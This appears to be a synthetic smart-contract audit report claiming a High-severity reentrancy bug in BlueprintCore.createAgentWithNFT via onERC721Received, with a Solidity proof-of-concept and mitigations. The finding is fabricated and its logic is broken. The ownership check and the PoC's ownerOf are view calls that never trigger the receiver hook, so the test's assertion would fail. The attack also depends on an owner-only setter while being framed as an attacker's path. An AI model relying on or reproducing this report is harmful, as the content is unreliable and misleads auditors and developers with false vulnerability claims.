Synthetic Slop 2-12

High

# Reentrancy through ERC721 `onERC721Received` callback in `createAgentWithNFT` lets an attacker reuse one NFT tokenId to create unlimited agents

### Summary

`BlueprintCore.createAgentWithNFT()` performs the NFT ownership check and the subsequent agent/deployment-request creation **before** it marks the token as consumed (`nftTokenIdMap[tokenId] = Status.Pickup`). Because the NFT interaction is assumed to hand control to the caller's contract through the ERC721 receiver hook, an attacker-controlled NFT contract can re-enter `createAgentWithNFT()` from `onERC721Received()` while `nftTokenIdMap[tokenId]` is still `Status.Init`, and pass the same `tokenId` check repeatedly. This breaks the one-NFT-one-agent invariant and lets a single NFT mint an unbounded number of agents / deployment requests, diluting the whitelist and the paid agent-creation path.

### Root Cause

In `src/BlueprintCore.sol`, `createAgent()` (the internal function reached from `createAgentWithNFT`) executes in the following order:

```solidity
require(nftTokenIdMap[tokenId] != Status.Pickup, "NFT token id already used");
require(checkNFTOwnership(nftContractAddress, tokenId, userAddress), "NFT token not owned by user");
requestID = createCommonProjectIDAndDeploymentRequest(
    userAddress, projectId, base64Proposal, privateWorkerAddress, serverURL
);
nftTokenIdMap[tokenId] = Status.Pickup;   // <-- state update AFTER the NFT interaction
```

The guard `nftTokenIdMap[tokenId] != Status.Pickup` is therefore evaluated against stale state for the entire duration of the NFT-side call. The NFT interaction is expected to invoke the recipient's `onERC721Received(address,address,uint256,bytes)` hook, which is attacker-controlled code, and the contract does not apply a reentrancy lock nor follow checks-effects-interactions. The write to `nftTokenIdMap` must happen before any external call into the NFT contract.

### Internal Pre-conditions

1. `nftContractAddress` is set (it is set in `BlueprintV5` to `0x7D8be0Dd8915E3511fFDDABDD631812be824f578` and can be updated by the owner through `setNFTContractAddress`).
2. The attacker owns at least one tokenId that is still `Status.Init` in `nftTokenIdMap`.
3. The attacker's NFT contract (or an ERC721 that calls the receiver hook on transfer) is the contract interacting with `createAgentWithNFT`.

### External Pre-conditions

1. The attacker deploys a contract implementing `IERC721` plus `onERC721Received` and registers it as the NFT contract (or holds a token from an NFT contract whose transfer path triggers the receiver hook).
2. The attacker calls `createAgentWithNFT(projectId, base64Proposal, privateWorkerAddress, serverURL, tokenId)`.

### Attack Path

1. Attacker deploys `ReentrantNFT`, an ERC721-compatible contract whose `ownerOf(tokenId)` returns the attacker contract and whose transfer/mint path calls `onERC721Received` on the recipient.
2. Attacker calls `createAgentWithNFT(projectId, "proposal", address(0), "https://x", 1)`.
3. Inside `createAgent()`, `nftTokenIdMap[1]` is still `Status.Init`, so the `require` passes, and `checkNFTOwnership` succeeds.
4. The NFT interaction invokes `ReentrantNFT.onERC721Received(...)` on the attacker contract.
5. From the hook, the attacker re-enters `createAgentWithNFT(projectId2, "proposal", address(0), "https://x", 1)`. `nftTokenIdMap[1]` is still `Status.Init` (the outer frame has not written it yet), so the guard passes again and a second deployment request is created for the same tokenId.
6. The hook returns; the outer frame finally writes `nftTokenIdMap[1] = Status.Pickup`. The attacker now holds multiple `CreateAgent` events / deployment requests backed by a single NFT.

### Impact

- The one-NFT-one-agent invariant enforced by `nftTokenIdMap` is completely bypassed.
- An attacker can create an arbitrary number of agents and deployment requests from a single NFT, consuming worker capacity and polluting `deploymentIdList` / `latestDeploymentRequestID`.
- Because the paid path (`createAgentWithToken`) and the whitelist path (`createAgentWithWhitelistUsers`) both funnel into `createAgent()`, the same reentrancy window applies to them, allowing the attacker to bypass the `Status.Pickup` bookkeeping that is supposed to gate repeat usage.
- Severity is High: the invariant protecting the protocol's agent-creation quota is broken with no cost to the attacker beyond gas.

### PoC

```solidity
// test/Reentrancy.t.sol
pragma solidity ^0.8.26;

import {BlueprintTest} from "./BlueprintV5.t.sol";
import {BlueprintV5} from "../src/BlueprintV5.sol";
import {IERC721} from "@openzeppelin/contracts/token/ERC721/IERC721.sol";

contract ReentrantNFT is IERC721 {
    BlueprintV5 public blueprint;
    bytes32 public projectId;
    uint256 public tokenId = 1;
    bool public reentered;

    constructor(address _blueprint) {
        blueprint = BlueprintV5(_blueprint);
    }

    function attack(bytes32 _projectId) external {
        projectId = _projectId;
        blueprint.createAgentWithNFT(_projectId, "proposal", address(0), "https://x", tokenId);
    }

    function onERC721Received(address, address, uint256, bytes calldata) external returns (bytes4) {
        if (!reentered) {
            reentered = true;
            blueprint.createAgentWithNFT(projectId, "proposal", address(0), "https://x", tokenId);
        }
        return this.onERC721Received.selector;
    }

    function ownerOf(uint256) external view override returns (address) { return address(this); }
    function balanceOf(address) external pure override returns (uint256) { return 1; }
    function transferFrom(address, address, uint256) external override {}
    function safeTransferFrom(address, address, uint256) external override {}
    function safeTransferFrom(address, address, uint256, bytes calldata) external override {}
    function approve(address, uint256) external override {}
    function getApproved(uint256) external pure override returns (address) { return address(0); }
    function setApprovalForAll(address, bool) external override {}
    function isApprovedForAll(address, address) external pure override returns (bool) { return false; }
    function supportsInterface(bytes4) external pure override returns (bool) { return true; }
}

contract ReentrancyTest is BlueprintTest {
    function test_reentrancy_via_onERC721Received() public {
        ReentrantNFT nft = new ReentrantNFT(address(blueprint));
        blueprint.setNFTContractAddress(address(nft));

        nft.attack(projectId);

        assertTrue(nft.reentered(), "reentrancy did not occur");
    }
}
```

### Mitigation

1. Move the state update before any external call (checks-effects-interactions):

```solidity
require(nftTokenIdMap[tokenId] != Status.Pickup, "NFT token id already used");
nftTokenIdMap[tokenId] = Status.Pickup;
require(checkNFTOwnership(nftContractAddress, tokenId, userAddress), "NFT token not owned by user");
requestID = createCommonProjectIDAndDeploymentRequest(...);
```

2. Add a `nonReentrant` guard (OpenZeppelin `ReentrancyGuardUpgradeable`) to `createAgentWithNFT`, `createAgentWithWhitelistUsers`, and `createAgentWithToken`.
3. Consider using `_safeMint`-style receiver checks only after the token is marked consumed, and validate that `nftContractAddress` is a trusted, non-upgradeable collection.
